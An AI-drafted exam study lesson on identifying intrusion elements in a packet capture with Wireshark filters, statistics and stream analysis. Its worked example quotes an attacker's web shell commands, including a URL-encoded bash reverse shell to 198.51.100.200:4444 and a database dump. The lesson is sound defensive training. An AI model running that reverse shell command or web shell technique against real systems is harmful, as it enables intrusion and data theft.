---
id: cbr-l-4.7
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-4.7]
lang: en
title: "Finding the key elements of an intrusion in a PCAP"
summary: "How to identify the key elements of an intrusion in a packet capture: source and destination addresses and ports, protocols, payloads, timing, and the attack stages, using Wireshark statistics, display filters and stream analysis."
origin: ai-draft
sources:
  - url: https://www.wireshark.org/docs/wsug_html_chunked/ChWorkBuildDisplayFilterSection.html
    title: "Building display filter expressions (Wireshark User's Guide)"
    checked: 2026-11-25
    expect: ["display filter"]
  - url: https://attack.mitre.org/tactics/TA0011/
    title: "Command and Control, tactic TA0011 (MITRE ATT&CK)"
    checked: 2026-11-25
    expect: ["command and control"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
A web hosting company's IDS raised a single alert overnight: "Possible web shell access" against one customer's server. The packet capture for the hour around the alert is 1.8 GB and contains traffic from hundreds of hosts. The SOC lead asks the analyst to find, in the PCAP, the attacker's address, the targeted server and service, how the attacker got in, what they did afterwards, and whether any command and control channel was set up, and to report the key elements in a form the incident responders can use.
:::

## What you need to know

### The key elements

When you analyze an intrusion in a PCAP, you are looking for the same elements every time:

| Element | Question | Where in Wireshark |
|---|---|---|
| Source address | Who is the attacker (or the infected host)? | IP header, Statistics > Endpoints |
| Destination address | Which host was targeted? | IP header, Conversations |
| Source port | Which client connection? (ties events together) | TCP/UDP header |
| Destination port | Which service was attacked? | TCP/UDP header |
| Protocol | Which application protocol? | Protocol column, Protocol Hierarchy |
| Payload | What was sent: exploit, command, file? | Packet bytes, Follow Stream |
| Timing | When did each step happen and in what order? | Time column, I/O graph |

From these you reconstruct the **stages**: reconnaissance, exploitation, installation, command and control, and actions on objectives.

### Getting an overview first

Large captures need a top-down approach:

- **Statistics > Protocol Hierarchy**: which protocols are present and in what proportions.
- **Statistics > Conversations**: which pairs of hosts exchanged the most data, with ports and durations.
- **Statistics > Endpoints**: which hosts are active.
- **Statistics > HTTP > Requests** (or similar for other protocols): which URLs were requested.
- **I/O Graph**: traffic over time, showing bursts and regular beacons.

### Display filters

**Display filters** narrow the view to relevant packets. Common examples:

```text
ip.addr == 203.0.113.66                     traffic to or from an address
ip.src == 203.0.113.66 && tcp.dstport == 80 requests from attacker to web
http.request.method == "POST"               HTTP POST requests
http.request.uri contains "cmd"             URIs containing a string
tcp.flags.syn == 1 && tcp.flags.ack == 0    connection attempts (SYN only)
tcp.stream eq 12                            one TCP conversation
dns.qry.name contains "example"             DNS queries for a name
frame.time >= "2026-11-24 02:00:00"         packets after a time
```

Filters can be combined with `&&`, `||` and `!`. Capture filters (BPF syntax, used by tcpdump) are different from display filters and are applied when capturing.

### Reading payloads

**Follow TCP Stream** (or HTTP Stream) shows the conversation as text: requests, parameters, responses, commands typed into a web shell and their output. This is where the intent of the attack becomes clear.

### Signs of each stage

- **Reconnaissance**: many SYNs to different ports (port scan), many requests for different paths (directory brute force), unusual user agents.
- **Exploitation**: requests with payloads (injection strings, upload of a script file, long or malformed input), followed by unusual responses.
- **Installation**: a file uploaded or downloaded, a new script requested on the server.
- **Command and control**: repeated connections at regular intervals, outbound connections from a server that normally only answers, unusual ports.
- **Actions on objectives**: large outbound transfers, database dumps, commands reading sensitive files.

### Building the timeline

A clear timeline is the most useful output of PCAP analysis. Use the frame time column set to UTC and write one line per significant event: first contact, exploit attempt, download of a tool, first beacon, and any data transfer. Include the frame number for each line, so another analyst can jump straight to the evidence. Gaps matter too: a regular beacon every 60 seconds that stops suddenly may mean the attacker changed channel or the host was turned off.

### Separating noise from the intrusion

A real capture also contains normal traffic: software updates, DNS lookups for cloud services, time synchronization and chatty collaboration tools. Filter these out step by step, for example with `!(dns.qry.name contains "microsoft")`, but record each exclusion so nothing relevant is hidden by mistake. Look again at the excluded traffic at the end, since attackers often hide command and control inside common protocols and well-known domains.

## How it works in practice

The analyst works through the capture.

```text
Step 1  Statistics > Conversations (TCP), sort by bytes
        203.0.113.66:various <-> 10.8.20.15:80     1,422 streams   9.8 MB
        10.8.20.15:various   <-> 198.51.100.200:4444  1 stream    52 MB   duration 41 min

Step 2  Filter: ip.src == 203.0.113.66 && tcp.flags.syn == 1 && tcp.flags.ack == 0
        01:52 to 01:54  SYNs to 10.8.20.15 ports 21, 22, 80, 443, 3306, 8080 (port scan)

Step 3  Filter: ip.src == 203.0.113.66 && http.request
        01:55 to 02:03  1,380 GET requests for /admin/, /backup/, /upload.php ... (directory brute force)
                        User-Agent: gobuster/3.6
        02:04:11  POST /upload.php  multipart file "img_1121.php" (contains PHP system() call)
        02:04:12  HTTP/1.1 200 OK "File uploaded"

Step 4  Filter: http.request.uri contains "img_1121.php"
        02:05:30  GET /uploads/img_1121.php?c=id          -> response "uid=33(www-data)"
        02:06:02  GET /uploads/img_1121.php?c=cat%20/var/www/config.php  -> DB password in response
        02:07:45  GET /uploads/img_1121.php?c=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/198.51.100.200/4444%200%3E%261%27

Step 5  tcp.stream for 10.8.20.15 -> 198.51.100.200:4444
        02:07:46 to 02:48  reverse shell; commands: mysqldump ... > /tmp/d.sql; then data sent over the shell (52 MB)
```

### Key elements for the responders

```text
Attacker IP         203.0.113.66 (scanning, brute force, web shell use)
C2 IP / port        198.51.100.200:4444 (reverse shell, outbound from server)
Target              10.8.20.15, HTTP on TCP 80, upload.php
Entry               Unrestricted file upload -> PHP web shell /uploads/img_1121.php
Actions             id, read config.php (DB password), reverse shell, mysqldump, 52 MB exfiltrated
Timeline (UTC)      01:52 scan, 01:55 brute force, 02:04 upload, 02:05 shell use, 02:07 reverse shell, 02:48 end
```

The responders now know which host to isolate, which file to remove, which credentials to rotate (the database password), which addresses to block, and that a database dump left the network.

### Prepare an incident timeline for review
A capture covers the service network from 14:00 to 14:20 UTC. The analyst receives a reverse proxy report, a server log and a packet summary. The proxy uses UTC, but the server log has no time zone label. A network sensor restarted at 14:12 and resumed collection at 14:14. A handoff that lists every timestamp in ascending order without these qualifications can give a false impression of precision.

Start with an ordinary service request present in both the proxy and server records. Ask the service owner to confirm the server clock configuration and compare several known requests across the interval. Keep the stored values and a separate normalized time column. If the offset varies between samples, record an uncertainty interval instead of forcing the events into a precise sequence.

The proxy reports a successful request before the sensor restart. The capture shows an outbound connection after collection resumes. The timeline supports the order of those observations. It leaves the activity during the restart unknown. Request the host process record and the application audit trail for the gap. A shared server address alone cannot establish that the earlier request caused the later connection.

Prepare two statements for the incident lead. One should describe what the capture directly establishes, including endpoints, observed timing and the relevant direction of traffic. The other should state the remaining questions about process ownership, data contents and service impact. Assign each question to the team that holds the corresponding records. Include the capture identifier and the exact missing interval in the handoff so the next shift can continue the review without repeating the initial reconstruction.

:::predict The PCAP shows a web shell upload followed by a successful request, then the server opens an outbound session to port 4444 and transfers 52 MB. What intrusion elements should the responder report?
Report the web server and upload path as the target and entry evidence, the outbound address and port as a likely command channel, and the transfer size and UTC sequence as impact evidence, with packet references.
:::

:::warning Common pitfalls
- **Scrolling packet by packet.** Start with statistics and conversations, then filter.
- **Confusing capture filters with display filters.** They use different syntax.
- **Missing the outbound connection.** Servers that start outbound sessions are a strong C2 sign.
- **Ignoring responses.** The server's reply shows whether an exploit succeeded.
- **Losing the timeline.** Record times in UTC for each step.
:::

:::exam-lens Exam focus
- Identify source and destination addresses and ports, protocols and payloads of an intrusion in a PCAP.
- Use Wireshark statistics, display filters and Follow Stream to find them.
- Reconstruct attack stages from packet evidence.
- Recognize signs of C2 such as reverse shells and regular outbound connections.
:::

## Summary

- Key elements are addresses, ports, protocols, payloads and timing.
- Statistics views give the overview; display filters narrow it down.
- Follow Stream reveals payloads, commands and responses.
- Reconstruct the stages: recon, exploitation, installation, C2, actions.
- Report findings as a clear list of indicators and a UTC timeline.
